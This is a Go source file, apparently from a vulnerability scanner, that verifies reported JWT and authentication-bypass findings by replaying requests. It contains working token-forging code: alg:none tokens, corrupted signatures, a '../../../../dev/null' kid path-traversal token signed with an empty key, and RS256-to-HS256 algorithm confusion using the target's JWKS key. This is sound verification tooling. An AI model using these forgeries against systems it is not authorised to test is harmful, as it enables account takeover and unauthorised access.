package server

import (
	"bytes"
	"cmp"
	"context"
	"crypto/hmac"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"encoding/pem"
	"fmt"
	"math/big"
	"net/http"
	"net/url"
	"regexp"
	"slices"
	"strings"
	"time"

	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/traffic"
)

const authBypassOracleName = "auth_jwt_bypass"

type jwtLocation struct {
	headerIndex int
	cookieName  string
	prefix      string
	raw         string
	headerB64   string
	payloadB64  string
	sigB64      string
	alg         string
}

var (
	advancedAuthVectorSubstrings = []string{
		"jku", "x5u", "jwk", "rs256", "hs256", "key confusion", "algorithm confusion",
		"weak secret", "brute", "crack", "expired", "exp claim", "mfa", "2fa",
		"oauth", "saml", "password reset", "session fixation",
		// Non-bypass JWT findings: the three basic controls cannot disprove them.
		"leak", "disclosure", "exposure", "hardcoded", "verbose",
	}
	// Short hints need word boundaries: plain substrings would match "login" for "log"
	// and "trace" for "race".
	advancedAuthVectorWords = regexp.MustCompile(`(?i)\b(kid|otp|nbf|sso|race|log|logs|logging)\b`)
	base64URLAlphabet       = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_"
)

func decodeBase64URL(s string) ([]byte, bool) {
	if s == "" {
		return nil, false
	}
	if b, err := base64.RawURLEncoding.DecodeString(s); err == nil {
		return b, true
	}
	if b, err := base64.URLEncoding.DecodeString(s); err == nil {
		return b, true
	}
	return nil, false
}

func parseRawJWT(candidate string) (headerB64, payloadB64, sigB64, alg string, ok bool) {
	parts := strings.Split(strings.TrimSpace(candidate), ".")
	if len(parts) != 3 || parts[0] == "" || parts[1] == "" {
		return "", "", "", "", false
	}
	headerJSON, okHeader := decodeBase64URL(parts[0])
	payloadJSON, okPayload := decodeBase64URL(parts[1])
	if !okHeader || !okPayload {
		return "", "", "", "", false
	}
	var hdr, payload map[string]any
	if json.Unmarshal(headerJSON, &hdr) != nil || hdr == nil {
		return "", "", "", "", false
	}
	if json.Unmarshal(payloadJSON, &payload) != nil || payload == nil {
		return "", "", "", "", false
	}
	algValue, _ := hdr["alg"].(string)
	return parts[0], parts[1], parts[2], strings.ToLower(strings.TrimSpace(algValue)), true
}

func splitAuthScheme(value string) (prefix, token string) {
	for _, scheme := range []string{"Bearer ", "JWT "} {
		if len(value) > len(scheme) && strings.EqualFold(value[:len(scheme)], scheme) {
			return value[:len(scheme)], strings.TrimSpace(value[len(scheme):])
		}
	}
	return "", value
}

func findJWTInHeaders(headers []traffic.ReplayHeader) (jwtLocation, bool) {
	for i, h := range headers {
		name := strings.ToLower(strings.TrimSpace(h.Name))
		if name == "cookie" || !isAuthHeaderName(name) {
			continue
		}
		prefix, token := splitAuthScheme(strings.TrimSpace(h.Value))
		if hb, pb, sb, alg, ok := parseRawJWT(token); ok {
			return jwtLocation{headerIndex: i, prefix: prefix, raw: token, headerB64: hb, payloadB64: pb, sigB64: sb, alg: alg}, true
		}
	}
	for i, h := range headers {
		if strings.ToLower(strings.TrimSpace(h.Name)) != "cookie" {
			continue
		}
		for _, pair := range strings.Split(h.Value, ";") {
			name, value, ok := strings.Cut(pair, "=")
			if !ok {
				continue
			}
			name, value = strings.TrimSpace(name), strings.TrimSpace(value)
			candidates := []string{value}
			if unescaped, err := url.QueryUnescape(value); err == nil && unescaped != value {
				candidates = append(candidates, unescaped)
			}
			for _, candidate := range candidates {
				if hb, pb, sb, alg, ok := parseRawJWT(candidate); ok {
					return jwtLocation{headerIndex: i, cookieName: name, raw: candidate, headerB64: hb, payloadB64: pb, sigB64: sb, alg: alg}, true
				}
			}
		}
	}
	return jwtLocation{}, false
}

func replaceJWTInHeaders(headers []traffic.ReplayHeader, loc jwtLocation, newToken string) []traffic.ReplayHeader {
	out := make([]traffic.ReplayHeader, len(headers))
	copy(out, headers)
	if loc.headerIndex < 0 || loc.headerIndex >= len(out) {
		return out
	}
	if loc.cookieName == "" {
		out[loc.headerIndex].Value = loc.prefix + newToken
		return out
	}
	pairs := strings.Split(out[loc.headerIndex].Value, ";")
	for i, pair := range pairs {
		name, _, ok := strings.Cut(pair, "=")
		if !ok || strings.TrimSpace(name) != loc.cookieName {
			continue
		}
		pairs[i] = strings.TrimSpace(name) + "=" + newToken
		break
	}
	out[loc.headerIndex].Value = strings.Join(pairs, ";")
	return out
}

func corruptJWTSignature(loc jwtLocation) (string, bool) {
	if loc.sigB64 == "" {
		return "", false
	}
	original, ok := decodeBase64URL(loc.sigB64)
	if !ok {
		return "", false
	}
	sig := []byte(loc.sigB64)
	// Start one char before the end: the trailing base64url char can carry padding-only
	// bits, and flipping it may leave the decoded signature unchanged.
	start := len(sig) - 2
	if start < 0 {
		start = 0
	}
	for i := start; i >= 0; i-- {
		for j := 0; j < len(base64URLAlphabet); j++ {
			alt := base64URLAlphabet[j]
			if alt == sig[i] {
				continue
			}
			candidate := make([]byte, len(sig))
			copy(candidate, sig)
			candidate[i] = alt
			if decoded, ok := decodeBase64URL(string(candidate)); ok && !bytes.Equal(decoded, original) {
				return loc.headerB64 + "." + loc.payloadB64 + "." + string(candidate), true
			}
		}
	}
	return "", false
}

func forgeAlgNoneJWT(loc jwtLocation, algValue string) (string, bool) {
	headerJSON, ok := decodeBase64URL(loc.headerB64)
	if !ok {
		return "", false
	}
	var hdr map[string]any
	if json.Unmarshal(headerJSON, &hdr) != nil || hdr == nil {
		return "", false
	}
	hdr["alg"] = algValue
	encoded, err := json.Marshal(hdr)
	if err != nil {
		return "", false
	}
	return base64.RawURLEncoding.EncodeToString(encoded) + "." + loc.payloadB64 + ".", true
}

func hasAdvancedJWTProbeHint(f *db.DBFinding) (wantExp, wantKid, wantConfusion bool) {
	if f == nil {
		return false, false, false
	}
	s := strings.ToLower(f.VulnClass + " " + f.Name + " " + f.Summary)
	wantExp = oracleContainsAny(s, "expired", "exp claim", "expiration")
	wantKid = advancedAuthVectorWords.MatchString(s) && regexp.MustCompile(`(?i)\bkid\b`).MatchString(s)
	wantConfusion = oracleContainsAny(s, "key confusion", "algorithm confusion", "alg confusion", "rs256", "hs256", "jwks")
	return wantExp, wantKid, wantConfusion
}

func isJWTExpiredAt(payloadB64 string, now time.Time) bool {
	payloadJSON, ok := decodeBase64URL(payloadB64)
	if !ok {
		return false
	}
	var claims map[string]any
	if json.Unmarshal(payloadJSON, &claims) != nil || claims == nil {
		return false
	}
	rawExp, ok := claims["exp"]
	if !ok || rawExp == nil {
		return false
	}
	var expUnix int64
	switch v := rawExp.(type) {
	case float64:
		expUnix = int64(v)
	case json.Number:
		expUnix, _ = v.Int64()
	default:
		return false
	}
	return expUnix > 0 && expUnix < now.UTC().Unix()-30
}

func signHS256JWT(headerMap map[string]any, payloadB64 string, secret []byte) (string, bool) {
	hdrBytes, err := json.Marshal(headerMap)
	if err != nil {
		return "", false
	}
	hdrB64 := base64.RawURLEncoding.EncodeToString(hdrBytes)
	signingInput := hdrB64 + "." + payloadB64
	mac := hmac.New(sha256.New, secret)
	_, _ = mac.Write([]byte(signingInput))
	sigB64 := base64.RawURLEncoding.EncodeToString(mac.Sum(nil))
	return signingInput + "." + sigB64, true
}

func forgeInvalidKidJWTs(loc jwtLocation) []struct {
	label string
	token string
} {
	headerJSON, ok := decodeBase64URL(loc.headerB64)
	if !ok {
		return nil
	}
	var baseHdr map[string]any
	if json.Unmarshal(headerJSON, &baseHdr) != nil || baseHdr == nil {
		return nil
	}
	var out []struct {
		label string
		token string
	}
	// Probe 1: /dev/null path-traversal kid signed with empty HS256 key.
	hdr1 := make(map[string]any, len(baseHdr)+2)
	for k, v := range baseHdr {
		hdr1[k] = v
	}
	hdr1["alg"] = "HS256"
	hdr1["kid"] = "../../../../dev/null"
	if tok, ok := signHS256JWT(hdr1, loc.payloadB64, nil); ok {
		out = append(out, struct{ label, token string }{"kid path traversal (/dev/null)", tok})
	}
	// Probe 2: nonexistent kid with original signature.
	hdr2 := make(map[string]any, len(baseHdr)+1)
	for k, v := range baseHdr {
		hdr2[k] = v
	}
	hdr2["kid"] = "artex-invalid-kid-99999"
	if hb, err := json.Marshal(hdr2); err == nil {
		tok := base64.RawURLEncoding.EncodeToString(hb) + "." + loc.payloadB64 + "." + loc.sigB64
		out = append(out, struct{ label, token string }{"invalid kid header", tok})
	}
	return out
}

func rsaPublicKeyPEMsFromJWKS(body []byte) [][]byte {
	var doc struct {
		Keys []struct {
			Kty string `json:"kty"`
			N   string `json:"n"`
			E   string `json:"e"`
		} `json:"keys"`
	}
	if json.Unmarshal(body, &doc) != nil {
		return nil
	}
	var pems [][]byte
	for _, k := range doc.Keys {
		if !strings.EqualFold(k.Kty, "RSA") || k.N == "" || k.E == "" {
			continue
		}
		nb, okN := decodeBase64URL(k.N)
		eb, okE := decodeBase64URL(k.E)
		if !okN || !okE || len(nb) == 0 || len(eb) == 0 {
			continue
		}
		eVal := int(new(big.Int).SetBytes(eb).Int64())
		if eVal <= 0 {
			continue
		}
		pub := &rsa.PublicKey{N: new(big.Int).SetBytes(nb), E: eVal}
		if der, err := x509.MarshalPKIXPublicKey(pub); err == nil {
			pems = append(pems, pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: der}))
		}
		if der1 := x509.MarshalPKCS1PublicKey(pub); len(der1) > 0 {
			pems = append(pems, pem.EncodeToMemory(&pem.Block{Type: "RSA PUBLIC KEY", Bytes: der1}))
		}
		if len(pems) >= 4 {
			break
		}
	}
	return pems
}

func (s *Server) forgeJWKSAlgConfusionJWTs(ctx context.Context, baseURL string, loc jwtLocation) []string {
	if !strings.HasPrefix(loc.alg, "rs") && !strings.HasPrefix(loc.alg, "ps") {
		return nil
	}
	u, err := url.Parse(baseURL)
	if err != nil || u.Scheme == "" || u.Host == "" {
		return nil
	}
	jwksURL := u.Scheme + "://" + u.Host + "/.well-known/jwks.json"
	if err := s.validateOracleURL(ctx, jwksURL); err != nil {
		return nil
	}
	res, err := s.oracleSend(ctx, traffic.ReplayRequest{
		Method: http.MethodGet,
		URL:    jwksURL,
	})
	if err != nil || res.Status < 200 || res.Status >= 300 || len(res.Body) == 0 {
		return nil
	}
	headerJSON, ok := decodeBase64URL(loc.headerB64)
	if !ok {
		return nil
	}
	var baseHdr map[string]any
	if json.Unmarshal(headerJSON, &baseHdr) != nil || baseHdr == nil {
		return nil
	}
	pems := rsaPublicKeyPEMsFromJWKS(res.Body)
	var out []string
	for _, pubPEM := range pems {
		hdr := make(map[string]any, len(baseHdr)+1)
		for k, v := range baseHdr {
			hdr[k] = v
		}
		hdr["alg"] = "HS256"
		if tok, ok := signHS256JWT(hdr, loc.payloadB64, pubPEM); ok {
			out = append(out, tok)
		}
	}
	return out
}

func isAuthRejectedResponse(res traffic.ReplayResult) bool {
	return res.Status == 401 || res.Status == 403 || res.AuthStale
}

func hasAdvancedAuthVectorHint(f *db.DBFinding) bool {
	if f == nil {
		return false
	}
	s := strings.ToLower(f.VulnClass + " " + f.Name + " " + f.Summary)
	return oracleContainsAny(s, advancedAuthVectorSubstrings...) || advancedAuthVectorWords.MatchString(s)
}

func findingMentionsJWT(f *db.DBFinding) bool {
	if f == nil {
		return false
	}
	s := strings.ToLower(f.VulnClass + " " + f.Name + " " + f.Summary)
	return oracleContainsAny(s, "jwt", "alg:none", "alg none")
}

func jwtHeadersTampered(headers []traffic.ReplayHeader) bool {
	loc, ok := findJWTInHeaders(headers)
	if !ok {
		return false
	}
	return loc.alg == "none" || loc.sigB64 == ""
}

func authProbeMatchesBaseline(res traffic.ReplayResult, normBase string) bool {
	return !res.AuthStale && res.Status >= 200 && res.Status < 300 &&
		hasStructuredDataKeys(res.Body) && normalizeDiffBody(res.Body) == normBase
}

func authProfileStatusRank(status string) int {
	switch strings.ToLower(strings.TrimSpace(status)) {
	case "valid":
		return 0
	case "refreshing":
		return 1
	case "stale":
		return 2
	case "unverified":
		return 3
	default:
		return 4
	}
}

func (s *Server) applyAuthenticatedProfile(ctx context.Context, f *db.DBFinding, base traffic.ReplayRequest) (traffic.ReplayRequest, bool) {
	if s == nil || s.m == nil || s.m.pg == nil || f == nil || f.TaskID == nil || *f.TaskID <= 0 {
		return traffic.ReplayRequest{}, false
	}
	sm := s.m.Sessions()
	if sm == nil {
		return traffic.ReplayRequest{}, false
	}
	profiles, err := s.m.pg.ListTaskAuthProfileSummaries(*f.TaskID)
	if err != nil {
		return traffic.ReplayRequest{}, false
	}
	candidates := make([]db.TaskAuthProfileSummary, 0, len(profiles))
	for _, p := range profiles {
		if strings.EqualFold(strings.TrimSpace(p.Role), "unauth") || strings.EqualFold(strings.TrimSpace(p.Status), "failed") {
			continue
		}
		candidates = append(candidates, p)
	}
	slices.SortStableFunc(candidates, func(a, b db.TaskAuthProfileSummary) int {
		return cmp.Compare(authProfileStatusRank(a.Status), authProfileStatusRank(b.Status))
	})
	for _, p := range candidates {
		candidate := base
		candidate.Headers = append([]traffic.ReplayHeader(nil), base.Headers...)
		if sm.ApplyProfile(ctx, *f.TaskID, p.Name, &candidate) != nil {
			continue
		}
		if !requestHasAuthHeaders(candidate.Headers) || jwtHeadersTampered(candidate.Headers) {
			continue
		}
		return candidate, true
	}
	return traffic.ReplayRequest{}, false
}

func (s *Server) buildAuthBaselineRequest(ctx context.Context, f *db.DBFinding, bindings []db.FindingTrafficBinding) (traffic.ReplayRequest, bool, bool) {
	if b := s.findBindingByRole(bindings, "baseline"); b != nil {
		if req, ok := s.bindingToReplayRequest(b); ok && requestHasAuthHeaders(req.Headers) && !jwtHeadersTampered(req.Headers) {
			return req, true, false
		}
	}
	proofReq, ok := s.buildProofRequest(f, bindings)
	if !ok {
		return traffic.ReplayRequest{}, false, false
	}
	hasAuth := requestHasAuthHeaders(proofReq.Headers)
	tampered := hasAuth && jwtHeadersTampered(proofReq.Headers)
	if hasAuth && !tampered {
		return proofReq, true, false
	}
	if enriched, ok := s.applyAuthenticatedProfile(ctx, f, proofReq); ok {
		return enriched, true, false
	}
	return proofReq, hasAuth, tampered
}

func (s *Server) runAuthBypassOracle(ctx context.Context, f *db.DBFinding, bindings []db.FindingTrafficBinding) OracleResult {
	baseReq, hasAuth, alreadyTampered := s.buildAuthBaselineRequest(ctx, f, bindings)
	if strings.TrimSpace(baseReq.URL) == "" {
		return oInc(authBypassOracleName, 0, "no proof URL or HTTP binding for auth/JWT verification")
	}
	if !isReadOnlyOracleMethod(baseReq.Method) {
		return oInc(authBypassOracleName, 0, "mutating method deferred to blind verifier for safety")
	}
	if !traffic.ClassifyReplaySafety(baseReq.Method, baseReq.URL, baseReq.Headers, baseReq.Body, nil).Safe {
		return oInc(authBypassOracleName, 0, "unsafe auth/session endpoint deferred to blind verifier")
	}
	if !hasAuth || alreadyTampered {
		return oInc(authBypassOracleName, 0, "no valid authenticated baseline credentials available; deferring to blind verifier")
	}

	baseRes, err := s.oracleSend(ctx, baseReq)
	controls := 1
	if err != nil {
		return oInc(authBypassOracleName, 0, err.Error())
	}
	if baseRes.AuthStale || baseRes.Status == 401 || baseRes.Status == 403 {
		return oStale(authBypassOracleName, controls, "authenticated baseline rejected or expired; cannot run auth bypass comparison")
	}
	if baseRes.Status < 200 || baseRes.Status >= 300 || !hasStructuredDataKeys(baseRes.Body) {
		return oInc(authBypassOracleName, controls, "authenticated baseline did not return a structured 2xx payload; deferring to blind verifier")
	}
	normBase := normalizeDiffBody(baseRes.Body)
	// Bypass probes must never let oracleSend swap a tampered token for a fresh session one.
	noRefreshCtx := context.WithValue(ctx, oracleSkipAutoRefreshCtxKey{}, true)

	unauthReq := baseReq
	unauthReq.Headers = filterReplayHeaders(baseReq.Headers, isAuthHeaderName)
	unauthRes, uErr := s.oracleSend(noRefreshCtx, unauthReq)
	if uErr != nil {
		return oInc(authBypassOracleName, controls, uErr.Error())
	}
	controls++
	unauthRejected := isAuthRejectedResponse(unauthRes)
	if authProbeMatchesBaseline(unauthRes, normBase) {
		if hasSensitiveAccountKeys(baseRes.Body) || isPrivilegedPath(baseReq.URL) {
			return oRes(authBypassOracleName, OracleProven, 3, controls,
				fmt.Sprintf("unauthenticated access verified: request without credentials returned identical HTTP %d sensitive/privileged payload", unauthRes.Status))
		}
		return oInc(authBypassOracleName, controls,
			"unauthenticated request matched baseline 2xx without sensitive/privileged markers (may be a public endpoint); deferring to blind verifier")
	}

	jwtLoc, hasJWT := findJWTInHeaders(baseReq.Headers)
	jwtTested, allJWTRejected := false, true
	if hasJWT {
		strongProof := unauthRejected || hasSensitiveAccountKeys(baseRes.Body) || isPrivilegedPath(baseReq.URL)
		if badSigTok, ok := corruptJWTSignature(jwtLoc); ok {
			jwtTested = true
			reqBadSig := baseReq
			reqBadSig.Headers = replaceJWTInHeaders(baseReq.Headers, jwtLoc, badSigTok)
			resBadSig, sendErr := s.oracleSend(noRefreshCtx, reqBadSig)
			if sendErr == nil {
				controls++
				if strongProof && authProbeMatchesBaseline(resBadSig, normBase) {
					return oRes(authBypassOracleName, OracleProven, 3, controls,
						fmt.Sprintf("JWT signature bypass verified: corrupted signature returned identical HTTP %d payload (unauth HTTP %d)", resBadSig.Status, unauthRes.Status))
				}
				if !isAuthRejectedResponse(resBadSig) {
					allJWTRejected = false
				}
			} else {
				allJWTRejected = false
			}
		}
		if noneTok, ok := forgeAlgNoneJWT(jwtLoc, "none"); ok {
			jwtTested = true
			reqNone := baseReq
			reqNone.Headers = replaceJWTInHeaders(baseReq.Headers, jwtLoc, noneTok)
			resNone, sendErr := s.oracleSend(noRefreshCtx, reqNone)
			if sendErr == nil {
				controls++
				if strongProof && authProbeMatchesBaseline(resNone, normBase) {
					return oRes(authBypassOracleName, OracleProven, 3, controls,
						fmt.Sprintf("JWT alg:none bypass verified: unsigned alg:none token returned identical HTTP %d payload (unauth HTTP %d)", resNone.Status, unauthRes.Status))
				}
				if !isAuthRejectedResponse(resNone) {
					allJWTRejected = false
				}
			} else {
				allJWTRejected = false
			}
		}

		// Advanced JWT validators (jwt_advanced): expired exp, invalid/traversal kid,
		// and RS256->HS256 algorithm confusion using the target's JWKS public key.
		// Only executed when finding metadata targets those vectors so standard
		// auth bypass control counts and non-bypass safety invariants stay intact.
		wantExp, wantKid, wantConfusion := hasAdvancedJWTProbeHint(f)
		if wantExp && strongProof && isJWTExpiredAt(jwtLoc.payloadB64, time.Now().UTC()) {
			return oRes("jwt_advanced", OracleProven, 3, controls,
				fmt.Sprintf("JWT expired token bypass verified: token with past exp claim returned HTTP %d (unauth HTTP %d)", baseRes.Status, unauthRes.Status))
		}
		if wantKid {
			for _, probe := range forgeInvalidKidJWTs(jwtLoc) {
				reqKid := baseReq
				reqKid.Headers = replaceJWTInHeaders(baseReq.Headers, jwtLoc, probe.token)
				resKid, sendErr := s.oracleSend(noRefreshCtx, reqKid)
				if sendErr == nil {
					controls++
					if strongProof && authProbeMatchesBaseline(resKid, normBase) {
						return oRes("jwt_advanced", OracleProven, 3, controls,
							fmt.Sprintf("JWT %s bypass verified: tampered token returned identical HTTP %d payload (unauth HTTP %d)", probe.label, resKid.Status, unauthRes.Status))
					}
				}
			}
		}
		if wantConfusion {
			for _, tok := range s.forgeJWKSAlgConfusionJWTs(noRefreshCtx, baseReq.URL, jwtLoc) {
				reqConf := baseReq
				reqConf.Headers = replaceJWTInHeaders(baseReq.Headers, jwtLoc, tok)
				resConf, sendErr := s.oracleSend(noRefreshCtx, reqConf)
				if sendErr == nil {
					controls++
					if strongProof && authProbeMatchesBaseline(resConf, normBase) {
						return oRes("jwt_advanced", OracleProven, 3, controls,
							fmt.Sprintf("JWT RS256-to-HS256 algorithm confusion verified via JWKS public key: forged HS256 token returned identical HTTP %d payload (unauth HTTP %d)", resConf.Status, unauthRes.Status))
					}
				}
			}
		}
	}

	if hasAdvancedAuthVectorHint(f) {
		return oInc(authBypassOracleName, controls,
			"basic unauth/JWT controls rejected, but finding references advanced auth/JWT technique; deferring to blind verifier")
	}
	if !jwtTested && findingMentionsJWT(f) {
		return oInc(authBypassOracleName, controls,
			"unauthenticated request rejected, but no JWT token found in baseline headers/cookies to test signature/alg:none; deferring to blind verifier")
	}
	if unauthRejected && (!jwtTested || allJWTRejected) {
		detail := fmt.Sprintf("unauthenticated control rejected with HTTP %d", unauthRes.Status)
		if jwtTested {
			detail += "; corrupted-signature and alg:none JWT controls were also rejected"
		}
		return oRes(authBypassOracleName, OracleDisproved, 0, controls, detail)
	}
	return oInc(authBypassOracleName, controls,
		fmt.Sprintf("ambiguous auth control response (unauth HTTP %d); deferring to blind verifier", unauthRes.Status))
}
